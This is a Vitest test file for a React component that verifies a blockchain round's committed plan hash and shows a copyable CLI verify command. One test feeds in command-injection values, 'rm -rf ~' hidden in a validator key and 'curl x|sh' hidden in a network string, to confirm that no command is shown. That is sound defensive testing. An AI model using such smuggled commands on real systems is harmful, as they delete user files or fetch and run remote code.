// @vitest-environment jsdom
import { createHash } from "node:crypto";
import { fireEvent, render, screen } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import roundFixture from "@/lib/fixtures/round-1-revealed.json";
import { canonicalJson } from "@/lib/canonical";
import { PlanFigures, PlanGuard, RevealedPill, VerifiedTimeline, VerifyStateProvider } from "./RoundVerify";
import { revealedTimeline } from "@/lib/round";
import type { RevealedRound } from "@/lib/schema";
import { VerifyHash } from "./VerifyHash";

const sha = (s: string) => createHash("sha256").update(Buffer.from(s, "utf8")).digest("hex");
const plan = roundFixture.plan;
const base = { roundId: 1, commitBlock: 16505, network: "test", validatorSs58: "5DRtzzejJ2YVSa7D4BGjA56WJBSuG2McrRHyMAPJP2chu5Qm" };

async function verify() {
  fireEvent.click(screen.getByRole("button", { name: "Verify plan hash" }));
  return screen.findByTestId("verify-result");
}

describe("VerifyHash", () => {
  it("prefers plan_canonical: hashes those exact bytes and shows ✓ MATCH", async () => {
    // a non-ASCII plan string, as Python escapes it: the bytes are hashed as published
    const canonical = '{"endpoints":[],"model":"z\\u00fcrich","nonce_hex":"00","round_id":1}';
    render(
      <VerifyHash {...base} committedHash={sha(canonical)} source={{ planCanonical: canonical, plan: { unrelated: true } }} />,
    );
    const result = await verify();
    expect(result.textContent).toContain("MATCH");
    expect(result.textContent).not.toContain("MISMATCH");
    expect(screen.getByText(/exact plan bytes the validator published/i)).toBeTruthy();
    // computed and committed hashes side by side, in mono
    const computed = screen.getByTestId("hash-computed");
    expect(computed.textContent?.replace(/\s/g, "")).toBe(sha(canonical));
    expect(screen.getByTestId("hash-committed").textContent?.replace(/\s/g, "")).toBe(sha(canonical));
  });

  it("falls back to re-serialising the plan for documents without plan_canonical", async () => {
    render(<VerifyHash {...base} committedHash={roundFixture.plan_hash} source={{ planCanonical: null, plan }} />);
    const result = await verify();
    expect(result.textContent).toContain("MATCH");
    expect(screen.getByText(/re-serialized in your browser/i)).toBeTruthy();
    expect(sha(canonicalJson(plan)!)).toBe(roundFixture.plan_hash);
  });

  it("shows ✗ MISMATCH when the bytes don't hash to the committed hash", async () => {
    render(<VerifyHash {...base} committedHash={"0".repeat(64)} source={{ planCanonical: null, plan }} />);
    const result = await verify();
    expect(result.textContent).toContain("MISMATCH");
    expect(result.getAttribute("data-outcome")).toBe("mismatch");
  });

  it("never claims a false MISMATCH when the browser can't rebuild the bytes", async () => {
    render(<VerifyHash {...base} committedHash={"0".repeat(64)} source={{ planCanonical: null, plan: { x: 2 ** 53 } }} />);
    const result = await verify();
    expect(result.textContent).not.toContain("MISMATCH");
    expect(result.textContent).toMatch(/curl \+ sha256 check below/i);
    expect(result.textContent).not.toMatch(/quantsnare verify/); // never point at a command that may not run
  });

  it("sealed: disabled, available after the reveal, committed hash still shown", () => {
    render(<VerifyHash {...base} committedHash={"ab".repeat(32)} source={null} />);
    const button = screen.getByRole("button", { name: "Verify plan hash" }) as HTMLButtonElement;
    expect(button.disabled).toBe(true);
    expect(screen.getByText(/available after reveal/i)).toBeTruthy();
    expect(screen.getByTestId("hash-committed").textContent?.replace(/\s/g, "")).toBe("ab".repeat(32));
  });

  it("honest copy: the browser checks against the hash recorded in the document, the chain check confirms it", async () => {
    render(<VerifyHash {...base} committedHash={roundFixture.plan_hash} source={{ planCanonical: null, plan }} />);
    const section = screen.getByRole("region", { name: /was this the plan committed/i });
    // never claims the browser compared against the chain, or that a MATCH alone proves "fixed before any probe"
    expect(section.textContent).toMatch(/plan hash recorded in this round.s document/i);
    expect(section.textContent).not.toMatch(/compares it with the hash the validator committed on chain/i);
    const result = await verify();
    expect(result.textContent).toMatch(/recorded in this document/i);
    expect(result.textContent).toMatch(/chain check below/i);
    expect(result.textContent).not.toMatch(/fixed before any probe/i);
  });

  it("one persistent live region: present before the click, the result swaps in inside it", async () => {
    render(<VerifyHash {...base} committedHash={roundFixture.plan_hash} source={{ planCanonical: null, plan }} />);
    const live = screen.getByRole("status");
    expect(live.getAttribute("aria-live")).toBe("polite");
    const result = await verify();
    expect(screen.getByRole("status")).toBe(live);
    expect(live.contains(result)).toBe(true);
    // step 2 (the chain check) sits directly under the result
    expect(live.nextElementSibling?.textContent).toMatch(/Committed on chain at block 16505/);
  });

  it.each([
    ["test", ""],
    ["ws://chain:9944", " This round ran on a local chain, so it can't be checked against a public chain."],
  ])("no recorded hash on %s: the note says whether the chain check can run", (network, tail) => {
    render(<VerifyHash {...base} network={network} committedHash={null} source={{ planCanonical: null, plan }} />);
    expect(document.getElementById("verify-nohash-note")!.textContent!.endsWith(`reads.${tail}`)).toBe(true);
  });

  it("a revealed round with no recorded hash: disabled, and says why", () => {
    render(<VerifyHash {...base} committedHash={null} source={{ planCanonical: null, plan }} />);
    const button = screen.getByRole("button", { name: "Verify plan hash" }) as HTMLButtonElement;
    expect(button.disabled).toBe(true);
    const why = document.getElementById(button.getAttribute("aria-describedby")!);
    expect(why?.textContent).toMatch(/no plan hash recorded/i);
    expect(why?.textContent).toMatch(/quantsnare verify --round 1/);
    expect(why?.textContent).not.toMatch(/public repo/i);
  });

  it("labels honestly: the commit block, a testnet explorer link and the verify command", () => {
    render(<VerifyHash {...base} committedHash={roundFixture.plan_hash} source={{ planCanonical: null, plan }} hashCheck="curl -s x" />);
    expect(screen.getByText(/Committed on chain at block/).textContent).toContain("16505");
    expect(screen.getByRole("link", { name: /block 16505 on taostats/i }).getAttribute("href")).toBe(
      "https://test.taostats.io/block/16505",
    );
    // testnet + public repo: the CLI is runnable and copyable
    expect(document.querySelector("[data-readonly-command]")).toBeNull();
    expect(screen.getByRole("button", { name: "Copy CLI command" })).toBeTruthy();
    expect(document.body.textContent).not.toMatch(/local chain|staged/i);
    const cli = screen.getByLabelText("Chain check · CLI", { selector: "pre" });
    expect(cli.textContent).toBe(
      `QS_NETWORK='${base.network}' uvx --from "git+https://github.com/1fakhri/quantsnare#subdirectory=subnet" quantsnare verify --round '1' --validator '${base.validatorSs58}'`,
    );
  });

  it("local chain: no explorer link, says there is no public explorer", () => {
    render(
      <VerifyHash {...base} network="ws://chain:9944" committedHash={roundFixture.plan_hash} source={{ planCanonical: null, plan }} />,
    );
    expect(screen.queryByRole("link", { name: /taostats/i })).toBeNull();
    expect(screen.getByText(/ran on a local chain, which has no public explorer/i)).toBeTruthy();
  });

  it("a local-chain round's CLI is read-only (no Copy, labelled LOCAL CHAIN, says it can't be checked); Copy verify command copies the runnable curl check (M12 + C5)", () => {
    render(<VerifyHash {...base} network="ws://chain:9944" committedHash={roundFixture.plan_hash} source={{ planCanonical: null, plan }} hashCheck="curl -s https://x/data/rounds/1.json | python3 -c ..." />);
    const readonly = document.querySelector("[data-readonly-command]")!;
    expect(readonly.textContent).toContain("quantsnare verify --round '1'");
    expect(readonly.textContent).not.toContain("QS_NETWORK");
    expect(readonly.textContent).toContain("LOCAL CHAIN");
    expect(readonly.textContent).toContain("This round ran on a local chain, so it can't be checked against a public chain.");
    expect(readonly.querySelector("button")).toBeNull();
    expect(document.body.textContent).not.toMatch(/staged|testnet deploy/i);
    const copy = screen.getByRole("button", { name: "Copy verify command" });
    expect(copy.closest("div.rounded-panel")!.textContent).toContain("curl -s https://x/data/rounds/1.json");
    expect(screen.getAllByRole("button", { name: /copy/i })).toHaveLength(1);
  });

  it.each([
    ["a malicious validator key", { validatorSs58: 'x"; rm -rf ~; echo "' }],
    ["a network from the document that isn't test, finney or local", { network: "ws://evil:9944; curl x|sh" }],
  ])("%s: no command to copy, a short notice instead", (_name, over) => {
    render(<VerifyHash {...base} {...over} committedHash={roundFixture.plan_hash} source={{ planCanonical: null, plan }} />);
    expect(screen.getByText(/No CLI command is shown/)).toBeTruthy();
    expect(screen.queryByLabelText(/Chain check · CLI/, { selector: "pre" })).toBeNull();
    expect(screen.queryByRole("button", { name: "Copy CLI command" })).toBeNull();
    expect(document.body.textContent).not.toMatch(/rm -rf|curl x/);
  });

  it("after a run the button turns ghost and says what happened, and when", async () => {
    render(<VerifyHash {...base} committedHash={roundFixture.plan_hash} source={{ planCanonical: null, plan }} />);
    await verify();
    const again = screen.getByRole("button", { name: /^Re-run \(matched \d\d:\d\d:\d\d\)$/ });
    expect(again.className).not.toContain("bg-accent");
  });

  it("a round that never revealed: nothing to verify, said plainly (not 'available after reveal')", () => {
    render(<VerifyHash {...base} committedHash={"ab".repeat(32)} source={null} missed />);
    expect((screen.getByRole("button", { name: "Verify plan hash" }) as HTMLButtonElement).disabled).toBe(true);
    expect(screen.getByText("This round never revealed, so the plan was never published. Nothing to verify.")).toBeTruthy();
    expect(screen.queryByText(/available after reveal/i)).toBeNull();
  });

  it("a MISMATCH reaches the rest of the page: pill, struck figures, Revealed ✕, dimmed matrix (M11)", async () => {
    const steps = revealedTimeline(roundFixture as unknown as RevealedRound);
    render(
      <VerifyStateProvider>
        <RevealedPill />
        <p data-testid="lede">
          caught <PlanFigures>9/10</PlanFigures>
        </p>
        <VerifiedTimeline steps={steps} network="local" />
        <PlanGuard>
          <div data-testid="matrix" />
        </PlanGuard>
        <VerifyHash {...base} committedHash={"0".repeat(64)} source={{ planCanonical: null, plan }} />
      </VerifyStateProvider>,
    );
    expect(screen.getByTestId("round-pill").textContent).toBe("Revealed");
    expect(screen.queryByTestId("matrix-mismatch")).toBeNull();
    await verify();
    expect(screen.getByTestId("round-pill").textContent).toBe("Hash mismatch");
    expect(screen.getByTestId("unverified-figures").tagName).toBe("S");
    expect(screen.getByTestId("lede").textContent).toContain("unverified: plan hash mismatch");
    const revealed = screen.getByText(/^Revealed$/, { selector: "li p" }).closest("li")!;
    expect(revealed.querySelector("[data-node]")!.getAttribute("data-node")).toBe("failed");
    expect(screen.getByTestId("matrix-mismatch")).toBeTruthy();
  });
});
